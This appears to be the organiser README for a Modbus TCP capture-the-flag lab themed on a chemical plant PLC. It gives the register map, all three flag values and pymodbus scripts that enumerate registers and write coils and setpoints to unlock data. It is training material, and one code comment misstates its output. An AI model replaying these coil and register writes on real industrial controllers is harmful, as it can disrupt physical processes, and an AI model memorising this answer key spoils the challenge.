# MODBUS-CTF-Docker
# ChemTech Industries — RGB Color Mixing Plant CTF

## | Modbus TCP Challenge | 3 Flags (Chained Progression)

---

## Scenario

> **INCIDENT REPORT — ChemTech Industries, Plant C-7**
>
> A routine audit of the ChemTech Industries RGB Color Mixing Plant revealed unauthorized modifications to the PLC controlling the chemical mixing process. An unknown threat actor accessed the Modbus TCP interface and planted hidden data across the register map. Plant engineers discovered anomalies in sensor readings and suspect the attacker embedded exfiltrated credentials and sabotage instructions inside the PLC memory.
>
> Your mission: Connect to the exposed PLC, enumerate its register map, interact with the system to unlock hidden data, and reverse-engineer the plant logic to extract all 3 flags.
>
> **Warning:** The system contains decoy data designed to mislead. Not everything you read is real.

---

## Quick Start

```bash
# Build and run
docker-compose up -d --build

# Verify
docker logs color-mixing-ctf
```

- **Modbus TCP:** Port `502`
- **Unit ID:** `1`
- **Protocol:** Modbus TCP (FC01–FC16)

---

## Challenge Structure

| Flag | Difficulty | Category | Encoding | Points |
|------|-----------|----------|----------|--------|
| FLAG 1 | Medium | Enumeration | Base64 | 100 |
| FLAG 2 | Medium | Interaction | HEX | 250 |
| FLAG 3 | Hard | Logic Exploitation | HEX → Base64 | 500 |

### FLAG 1 — "The Register Dump" (Medium)

**Objective:** Discover and read Modbus holding registers, reconstruct and decode hidden data.

- Flag is stored as Base64-encoded ASCII across multiple holding registers
- Player must enumerate register ranges to find the data
- Decoded output contains the flag **and a hint** pointing to the next step

### FLAG 2 — "Maintenance Override" (Medium)

**Objective:** Write to a specific coil to trigger a system state change, then read newly unlocked registers.

- A specific coil must be written to activate maintenance mode
- Once activated, a previously-empty register range becomes populated with HEX-encoded flag data
- The decoded flag contains a pointer to the next challenge step
- **State-based:** If the coil is turned off, the registers re-lock (return to zeros)

### FLAG 3 — "The RGB Formula" (Hard)

**Objective:** Reverse-engineer the plant's mixing logic, discover the correct RGB ratio, and satisfy a multi-variable condition.

- Player must find the target RGB values (stored with an offset trick)
- Player must discover the calibration offset in a hidden register range
- Player must write the correct RGB values to specific registers
- Only when all 3 values match simultaneously does the final flag appear
- Flag uses multi-layer encoding: ASCII → HEX → Base64
- **Includes:** Decoy data, offset addressing trick, state-based unlock

---

## Register Map (Partial — For Organizers)

### Holding Registers (FC03 — Function Code 3)

| Address Range | Description | Notes |
|--------------|-------------|-------|
| 0–9 | Plant metadata | Status, year, batch ID, company name |
| 50–52 | **RGB Tank Levels** | Player writes R/G/B values here |
| 53–59 | Tank parameters | Capacity, volume, temp, pressure, flow |
| 100–159 | **FLAG 1 data** | Base64-encoded (always readable) |
| 200–219 | **DECOY data** | Fake flag (Base64) — misleads scanners |
| 300–349 | **FLAG 2 data** | HEX-encoded — **LOCKED** until Coil 99 = True |
| 400–449 | **FLAG 3 data** | HEX→B64 — **LOCKED** until RGB match |
| 500–502 | Target RGB hints | Values are target + offset (offset trick!) |
| 503–507 | Offset pointer | ASCII: "OFFSET:900" |
| 600–609 | Decoy registers | 0xDEAD, 0xBEEF, 0xCAFE, etc. |
| 900 | **Calibration offset** | The offset value (53) |
| 901–906 | Calibration label | ASCII: "CALIBRATION" |

### Coils (FC01/FC05)

| Address | Description | Notes |
|---------|-------------|-------|
| 0 | Emergency Stop | E-Stop |
| 1 | Red Valve | Open/Close |
| 2 | Green Valve | Open/Close |
| 3 | Blue Valve | Open/Close |
| 4 | Mixer Motor | On/Off |
| **99** | **Maintenance Mode** | **Write True → unlocks FLAG 2** |
| 100 | System Reset | Reset |

### Input Registers (FC04)

| Address | Description |
|---------|-------------|
| 0–4 | Sensor readings (temp, pressure, flow, level, alarm) |
| 10–12 | Current RGB ratio (mirrors HR 50–52) |
| 13 | Mix quality % (100 when RGB matched) |
| 14 | Mix status (0=idle, 1=mixing, 2=complete) |
| 50–54 | Decoy sensor data |

### Discrete Inputs (FC02)

| Address | Description |
|---------|-------------|
| 0–2 | Tank level OK (Red, Green, Blue) |
| 3 | Mixer Running |
| 4 | System Alarm |
| 5 | Maintenance Mode Active |

---

## Intended Solution Path

### Step 1 — Reconnaissance

```bash
# Scan for Modbus service
nmap -sV -p 502 <target_ip>

# Identify device
python3 -c "
from pymodbus.client import ModbusTcpClient
c = ModbusTcpClient('<target_ip>', port=502)
c.connect()
# Read plant metadata
r = c.read_holding_registers(0, 10, slave=1)
print('Metadata:', r.registers)
c.close()
"
```

### Step 2 — FLAG 1: Register Enumeration

```bash
# Enumerate holding registers in blocks
# Player discovers data at HR 100+
python3 -c "
from pymodbus.client import ModbusTcpClient
import base64

c = ModbusTcpClient('<target_ip>', port=502)
c.connect()

# Read HR 100-159
r = c.read_holding_registers(100, 60, slave=1)
chars = []
for reg in r.registers:
    hi = (reg >> 8) & 0xFF
    lo = reg & 0xFF
    if hi > 0: chars.append(chr(hi))
    if lo > 0: chars.append(chr(lo))

b64_str = ''.join(chars)
print('Base64:', b64_str)
print('Decoded:', base64.b64decode(b64_str).decode())
c.close()
"
```

**Result:**
```
CTF{Ch3m_R3g1st3r_Dump_2026} | HINT: Write TRUE to coil 99 to enter maintenance mode
```

**FLAG 1:** `CTF{Ch3m_R3g1st3r_Dump_2026}`

### Step 3 — FLAG 2: Coil Write + State Unlock

```bash
# Write coil 99 = True (maintenance mode)
python3 -c "
from pymodbus.client import ModbusTcpClient
import time

c = ModbusTcpClient('<target_ip>', port=502)
c.connect()

# Activate maintenance mode
c.write_coil(99, True, slave=1)
time.sleep(1)

# Read unlocked registers HR 300-349
r = c.read_holding_registers(300, 50, slave=1)
chars = []
for reg in r.registers:
    hi = (reg >> 8) & 0xFF
    lo = reg & 0xFF
    if hi > 0: chars.append(chr(hi))
    if lo > 0: chars.append(chr(lo))

hex_str = ''.join(chars)
print('HEX:', hex_str)
print('Decoded:', bytes.fromhex(hex_str).decode())
c.close()
"
```

**Result:**
```
CTF{V4lv3_Ov3rr1d3_M41nt_M0d3}>>HR500
```

**FLAG 2:** `CTF{V4lv3_Ov3rr1d3_M41nt_M0d3}`

The hint `>>HR500` tells the player to check holding register 500.

### Step 4 — FLAG 3: RGB Logic Exploitation

```bash
# Step 4a: Read target RGB hints (with offset)
python3 -c "
from pymodbus.client import ModbusTcpClient

c = ModbusTcpClient('<target_ip>', port=502)
c.connect()

# Read HR 500-507 (target hints)
r = c.read_holding_registers(500, 8, slave=1)
print(f'HR500 (R+offset): {r.registers[0]}')   # 200
print(f'HR501 (G+offset): {r.registers[1]}')   # 111
print(f'HR502 (B+offset): {r.registers[2]}')   # 254

# Decode hint text from HR 503-507 → 'OFFSET:900'
chars = []
for reg in r.registers[3:]:
    hi = (reg >> 8) & 0xFF
    lo = reg & 0xFF
    if hi > 0: chars.append(chr(hi))
    if lo > 0: chars.append(chr(lo))
print(f'Hint: {chr(46).join(chars)}')  # OFFSET:900

# Read calibration offset from HR 900
r = c.read_holding_registers(900, 1, slave=1)
offset = r.registers[0]
print(f'Offset (HR900): {offset}')  # 53

# Calculate actual target
print(f'Target R: {200 - offset}')   # 147
print(f'Target G: {111 - offset}')   # 58
print(f'Target B: {254 - offset}')   # 201
c.close()
"
```

```bash
# Step 4b: Write correct RGB and read FLAG 3
python3 -c "
from pymodbus.client import ModbusTcpClient
import base64, time

c = ModbusTcpClient('<target_ip>', port=502)
c.connect()

# Write correct RGB values
c.write_register(50, 147, slave=1)  # Red
c.write_register(51, 58, slave=1)   # Green
c.write_register(52, 201, slave=1)  # Blue
time.sleep(1)

# Read FLAG 3 (HR 400-449)
r = c.read_holding_registers(400, 50, slave=1)
chars = []
for reg in r.registers:
    hi = (reg >> 8) & 0xFF
    lo = reg & 0xFF
    if hi > 0: chars.append(chr(hi))
    if lo > 0: chars.append(chr(lo))

b64_str = ''.join(chars)
print('Layer 1 (Base64):', b64_str)

hex_str = base64.b64decode(b64_str).decode()
print('Layer 2 (HEX):', hex_str)

flag3 = bytes.fromhex(hex_str).decode()
print('FLAG 3:', flag3)
c.close()
"
```

**Result:**
```
Layer 1 (Base64): NDM1NDQ2N2I1MjQ3NDI1ZjRkMzE3ODVm...
Layer 2 (HEX): 4354467b5247425f4d31785f4d3473...
FLAG 3: CTF{RGB_M1x_M4st3r_Expl01t}
```

**FLAG 3:** `CTF{RGB_M1x_M4st3r_Expl01t}`

---

## Flag Summary

| Flag | Value | Encoding | Unlock Condition |
|------|-------|----------|-----------------|
| 1 | `CTF{Ch3m_R3g1st3r_Dump_2026}` | Base64 | Always readable (HR 100-159) |
| 2 | `CTF{V4lv3_Ov3rr1d3_M41nt_M0d3}` | HEX | Write Coil 99 = True |
| 3 | `CTF{RGB_M1x_M4st3r_Expl01t}` | HEX → Base64 | Set HR50=147, HR51=58, HR52=201 |

---

## Anti-Cheat / Misdirection Features

1. **Decoy Flag (HR 200-219):** Contains `CTF{FAKE_this_is_not_the_flag}` in Base64 — catches players who scan without analyzing
2. **Offset Trick (HR 500-502):** Target RGB values are stored as `value + 53`; players must discover offset in HR 900 and subtract
3. **Decoy Registers (HR 600-609):** Contains `0xDEAD`, `0xBEEF`, `0xCAFE`, `0x1337` — looks interesting but is meaningless
4. **State-Based Locking:** FLAGS 2 and 3 return all zeros until their unlock conditions are met
5. **Re-Locking:** If coil 99 is turned off or RGB values change, flags disappear again
6. **Decoy Sensor Data (IR 50-54):** Misleading sensor values in input registers

---

## Recommended Tools for Players

- `nmap` with Modbus scripts (`--script modbus-discover`)
- `pymodbus` (Python library)
- `modbus-cli` (command-line tool)
- `mbtget` (Modbus TCP client)
- CyberChef (for encoding/decoding)
- Wireshark with Modbus TCP dissector

---

## Organizer Hints (Optional — Give to Stuck Players)

| Hint Level | Hint |
|-----------|------|
| Hint 1 | "The plant stores data in ASCII across holding registers. Try reading blocks of registers and converting to characters." |
| Hint 2 | "Not all data is available immediately. Some registers only populate after you interact with the system." |
| Hint 3 | "The values in HR 500-502 look like target values, but they're not exact. Look for a calibration register." |
| Hint 4 | "Check register 900 — it contains an important number." |
| Hint 5 | "The final flag uses double encoding: first decode Base64, then decode HEX to ASCII." |

---

## Technical Notes

- **Deterministic:** No randomness — all state changes are driven by player input
- **Background Thread:** A state monitor thread checks coil 99 and RGB values every 500ms
- **Pymodbus 3.6.3:** Using stable release for reliability
- **Docker:** Single container, no external dependencies
- **Port:** Standard Modbus TCP port 502 (requires root/privileged container)
